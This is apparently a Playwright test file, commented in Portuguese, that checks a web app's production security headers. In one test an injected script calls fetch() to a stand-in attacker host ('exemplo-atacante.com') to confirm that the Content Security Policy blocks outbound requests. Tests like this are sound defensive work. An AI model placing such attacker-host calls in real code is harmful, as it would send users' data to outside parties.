import { expect, test } from "@playwright/test";

// S3 (T67): cabeçalhos de segurança no build de produção.
test.describe("Cabeçalhos de segurança", () => {
  test("toda página sai com CSP, sem moldura, nosniff e sem Referer", async ({
    request,
  }) => {
    for (const caminho of ["/entrar", "/termos", "/ouvir"]) {
      const r = await request.get(caminho);
      const h = r.headers();
      expect(h["content-security-policy"]).toContain("frame-ancestors 'none'");
      expect(h["content-security-policy"]).toContain("object-src 'none'");
      expect(h["x-frame-options"]).toBe("DENY");
      expect(h["x-content-type-options"]).toBe("nosniff");
      expect(h["referrer-policy"]).toBe("no-referrer");
      expect(h["permissions-policy"]).toContain("microphone=(self)");
      expect(h["strict-transport-security"]).toContain("max-age=63072000");
      expect(h["x-powered-by"]).toBeUndefined();
    }
  });

  test("um script injetado não manda nada para fora", async ({ page }) => {
    const bloqueios: string[] = [];
    page.on("console", (m) => {
      if (/Content Security Policy/.test(m.text())) bloqueios.push(m.text());
    });
    await page.goto("/entrar");
    await page.evaluate(async () => {
      await fetch("https://exemplo-atacante.com/x").catch(() => undefined);
    });
    await expect.poll(() => bloqueios.length).toBeGreaterThan(0);
  });
});
